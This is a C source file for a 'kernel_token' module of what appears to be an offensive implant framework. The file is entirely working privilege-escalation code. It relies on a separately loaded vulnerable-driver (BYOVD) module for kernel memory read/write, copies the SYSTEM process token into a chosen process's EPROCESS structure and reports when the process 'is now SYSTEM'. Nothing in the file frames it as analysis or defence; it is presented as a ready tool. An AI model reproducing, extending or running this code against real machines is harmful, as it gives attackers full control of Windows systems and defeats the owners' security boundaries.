#include "../../module_interface.h"
#include "../byovd/byovd.h"

// Pull the kernel helpers + g_active_driver into this TU so the module DLL
// links standalone (no link-time dependency on byovd.dll).
#include "../byovd/kern_helpers.c"

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "kernel_token",
    .description = "Kernel-level token steal: copy SYSTEM token to target process via kernel R/W"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Direct kernel object manipulation: read SYSTEM process token, write it into
// the target process EPROCESS. This bypasses all userland token checks because
// the kernel's token pointer is overwritten directly in memory.
//
// Requires: BYOVD module already loaded and initialized (kernel R/W active).

extern DRIVER_OPS* g_active_driver; // set by byovd module

// Args: "<target_pid|self>" — PID to elevate, or "self" for current process
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <pid|self>\nRequires byovd module loaded first";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (!g_active_driver) {
        const char* err = "no kernel R/W driver loaded - run byovd module first";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[64];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    DWORD target_pid;
    if (_stricmp(input, "self") == 0)
        target_pid = GetCurrentProcessId();
    else
        target_pid = (DWORD)atoi(input);

    if (target_pid == 0) {
        const char* err = "invalid PID";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Find SYSTEM (PID 4) EPROCESS
    ULONG_PTR system_eprocess = kern_get_eprocess(4);
    if (!system_eprocess) {
        const char* err = "failed to locate System EPROCESS";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Find target EPROCESS
    ULONG_PTR target_eprocess = kern_get_eprocess(target_pid);
    if (!target_eprocess) {
        char err[128];
        int len = wsprintfA(err, "failed to locate EPROCESS for PID %lu", target_pid);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    ULONG_PTR token_offset = kern_get_eprocess_token_offset();

    // Read SYSTEM token (this is an EX_FAST_REF — low 4 bits are refcount)
    ULONG_PTR system_token = 0;
    if (!g_active_driver->read(system_eprocess + token_offset, &system_token, sizeof(system_token))) {
        const char* err = "failed to read SYSTEM token";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Read current target token for reporting
    ULONG_PTR old_token = 0;
    g_active_driver->read(target_eprocess + token_offset, &old_token, sizeof(old_token));

    // Overwrite target token with SYSTEM token
    if (!g_active_driver->write(target_eprocess + token_offset, &system_token, sizeof(system_token))) {
        const char* err = "failed to write SYSTEM token to target";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Verify the write
    ULONG_PTR verify_token = 0;
    g_active_driver->read(target_eprocess + token_offset, &verify_token, sizeof(verify_token));

    char result[512];
    int len = wsprintfA(result,
        "kernel token steal complete\n"
        "  target PID:      %lu\n"
        "  EPROCESS:        0x%llX\n"
        "  old token:       0x%llX\n"
        "  SYSTEM token:    0x%llX\n"
        "  verified token:  0x%llX\n"
        "  status:          %s",
        target_pid,
        (unsigned long long)target_eprocess,
        (unsigned long long)old_token,
        (unsigned long long)system_token,
        (unsigned long long)verify_token,
        (verify_token == system_token) ? "SUCCESS - process is now SYSTEM" : "MISMATCH - verify manually");

    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
